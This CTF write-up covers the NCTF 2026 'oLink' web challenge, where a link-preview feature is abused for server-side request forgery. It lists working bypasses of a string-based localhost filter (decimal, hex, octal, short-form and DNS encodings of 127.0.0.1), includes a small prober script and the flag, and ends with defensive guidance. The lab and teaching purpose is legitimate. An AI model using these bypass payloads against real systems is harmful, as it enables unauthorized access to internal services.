---
title: "NCTF 2026: oLink (SSRF through link preview)"
description: "The link previews of a small social network lead to an internal service: an SSRF."
date: 2026-11-30 09:10:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Web (SSRF) |
| **Flag** | `NCTF{294c1bd377d4fd025ae7af87}` |
| **Solved By** | **5KY11D01** |

---

![oLink: overview](/assets/img/posts/nctf/nctf-olink-01-brief.svg){: .shadow .rounded-10 }


### oLink write-up

"LinkCard" is a mini social network (Flask): you post a message, and any **URL** is automatically turned into a **preview card**. The server therefore fetches the URL itself, which is an **SSRF** (Server-Side Request Forgery). The flag sits on an internal service.

#### Reconnaissance

```bash
curl -s -I https://<instance>/            # 302 -> /login (Flask)
# /register: captcha "8 + 4 ?" stored in the signed session (Flask cookie)
```

We register (answer the displayed captcha with the cookie from the **same** response), log in, and find the composer. Posting `http://example.com`, the preview card shows **"Example Domain"**: the server did fetch the page and extracted its `<title>`. **That is our leak channel**: we can read the title of any URL the server can reach.

The publish endpoint is `POST /feed` (field `content`).

#### The flaw and bypassing the filter

We test internal targets:

```
http://127.0.0.1:5000/login   -> card WITH NO title   (filtered)
http://example.com            -> "Example Domain"     (allowed)
```

An **SSRF filter** blocks internal addresses... but only in literal form (`127.0.0.1`, `localhost`). We bypass it by **rewriting the IP**:

```
http://2130706433:5000/login   -> "Login - LinkCard"   (= 127.0.0.1 in decimal)
http://0x7f000001:5000/login   -> OK  (hexadecimal)
http://127.1:5000/login        -> OK
http://0177.0.0.1:5000/login   -> OK  (octal)
http://127.0.0.1.nip.io:5000/  -> OK  (DNS that resolves to 127.0.0.1)
```

`2130706433` is the decimal integer of `127.0.0.1` (`127*256^3 + 0 + 0 + 1`). The filter compares strings, not resolved IPs, which is the bypass.

#### Exploitation: internal scan + title read

We enumerate internal routes and ports through the SSRF and read the returned `<title>`. A localhost port scan reveals an admin service:

```
http://2130706433:8081/  ->  "LinkCard Internal Admin - NCTF{294c1bd377d4fd025ae7af87}"
```

The flag is directly in the `<title>` of the internal admin (port 8081), unreachable from outside but reachable by the server.

```python
# prober skeleton: post a URL, read the preview card title
r = session.post(BASE+"/feed", data={"content": "X "+url+" X"})
title = re.search(r'<strong class="link-card-title">(.*?)</strong>', r.text, re.S)
```

#### The logic behind the challenge

SSRF exploits a **positional trust**: the server, sitting behind the firewall, can reach internal resources the attacker cannot. By handing a URL to a legitimate feature ("link preview"), we hijack the server into acting as a **proxy** toward the internal network, cloud metadata, or admin services "hidden" on localhost. The challenge adds a realistic layer: a naive filter based on **string comparison** (`"127.0.0.1"`, `"localhost"`). But a single IP address has countless representations (decimal, octal, hexadecimal, short forms, third-party DNS): filtering text is doomed. The lesson: a feature as harmless as a link preview is a powerful attack primitive, and an "internal" service is never protected by obscurity alone.

#### How to defend against it

Validate the target **after DNS resolution**, not on the typed string: resolve the hostname, then **reject any private, loopback, link-local, or reserved IP** (`127.0.0.0/8`, `10/8`, `172.16/12`, `192.168/16`, `169.254/16`, `::1`, and so on), and beware of **DNS rebinding** (re-check the actually-contacted IP, or use a pinned resolver). Restrict the allowed **schemes** (`http`/`https` only, never `file`, `gopher`, `dict`), **forbid following redirects** to internal addresses, and place the fetcher in a **segregated egress network** (domain allow-list, no access to localhost or cloud metadata). Finally, do **not run a cleartext admin panel on localhost** trusting that it is "not exposed": authenticate it anyway.


![oLink: exploit run](/assets/img/posts/nctf/nctf-olink-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
